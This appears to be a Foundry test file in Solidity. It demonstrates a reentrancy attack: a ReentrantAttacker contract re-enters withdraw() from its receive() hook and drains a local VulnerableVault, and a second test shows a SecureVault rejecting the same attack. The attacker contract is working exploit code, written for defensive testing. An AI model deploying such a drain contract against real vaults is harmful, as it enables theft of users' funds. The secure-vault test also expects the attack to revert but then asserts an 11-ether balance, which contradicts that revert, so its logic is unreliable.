// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Test} from "forge-std/Test.sol";
import {VulnerableVault} from "../contracts/vulnerable/VulnerableVault.sol";
import {SecureVault} from "../contracts/secure/SecureVault.sol";

contract ReentrantAttacker {
    VulnerableVault private immutable vault;

    constructor(VulnerableVault vault_) {
        vault = vault_;
    }

    function attack() external payable {
        require(msg.value > 0, "fund attacker");
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();
        }
    }
}

contract ReentrancyTest is Test {
    VulnerableVault private vulnerable;
    SecureVault private secure;

    address private victim = makeAddr("victim");
    address private attacker = makeAddr("attacker");

    function setUp() public {
        vulnerable = new VulnerableVault();
        secure = new SecureVault();

        vm.deal(victim, 20 ether);
        vm.deal(attacker, 2 ether);

        vm.prank(victim);
        vulnerable.deposit{value: 10 ether}();

        vm.prank(victim);
        secure.deposit{value: 10 ether}();
    }

    function test_VulnerableVaultCanBeDrainedByReentrancy() public {
        ReentrantAttacker exploit = new ReentrantAttacker(vulnerable);
        vm.prank(attacker);
        exploit.attack{value: 1 ether}();

        assertEq(address(vulnerable).balance, 0, "vault should be drained in local fixture");
        assertGt(address(exploit).balance, 1 ether, "attacker should profit beyond initial deposit");
        assertEq(vulnerable.balances(address(exploit)), 0);
    }

    function test_SecureVaultBlocksReentrancy() public {
        ReentrantAttackerAgainstSecure exploit = new ReentrantAttackerAgainstSecure(secure);
        vm.prank(attacker);
        vm.expectRevert();
        exploit.attack{value: 1 ether}();

        assertEq(address(secure).balance, 11 ether, "secure vault retains all deposits");
    }
}

contract ReentrantAttackerAgainstSecure {
    SecureVault private immutable vault;

    constructor(SecureVault vault_) {
        vault = vault_;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();
        }
    }
}
